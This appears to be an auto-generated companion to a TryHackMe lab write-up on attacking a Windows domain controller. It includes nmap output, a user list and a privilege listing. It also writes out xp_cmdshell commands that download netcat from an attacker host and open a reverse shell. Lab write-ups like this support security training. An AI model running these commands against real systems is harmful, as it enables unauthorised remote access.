# Basic Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4E3B6B87BED08E46`
> Repository: munazzir/Tryhackme-Writeup
> Original path: USTOUN.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/USTOUN.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Basic Enumeration.

## Concept

Reproduce the documented solution for Basic Enumeration and recover the flag.

## Objective

Reproduce the documented solution for Basic Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, python, file, crackmapexec, impacket

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE        VERSION
53/tcp   open  domain         Simple DNS Plus
88/tcp   open  kerberos-sec   Microsoft Windows Kerberos (server time: 2021-05-17 04:53:58Z)
135/tcp  open  msrpc          Microsoft Windows RPC
139/tcp  open  netbios-ssn    Microsoft Windows netbios-ssn
389/tcp  open  ldap           Microsoft Windows Active Directory LDAP (Domain: ustoun.local0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http     Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap           Microsoft Windows Active Directory LDAP (Domain: ustoun.local0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server?
| rdp-ntlm-info: 
|   Target_Name: DC01
|   NetBIOS_Domain_Name: DC01
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: ustoun.local
|   DNS_Computer_Name: DC.ustoun.local
|   DNS_Tree_Name: ustoun.local
|   Product_Version: 10.0.17763
|_  System_Time: 2021-05-17T04:55:06+00:00
| ssl-cert: Subject: commonName=DC.ustoun.local
| Not valid before: 2021-01-31T19:39:34
|_Not valid after:  2021-08-02T19:39:34
|_ssl-date: 2021-05-17T04:55:15+00:00; +55s from

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
cat userlist.txt

Administrator
Guest
krbtgt
DC$
SVC-Kerb
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
+ sudo python3 -m http.server 80

+ SQL> EXEC xp_cmdshell 'mkdir C:\munaz'

+ SQL> EXEC xp_cmdshell 'powershell.exe -c curl http://$IP/nc64.exe -o C:\munaz\nc64.exe'

+ SQL> EXEC xp_cmdshell 'C:\munaz\nc64.exe -e cmd $IP 443'

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `USTOUN.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/USTOUN.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
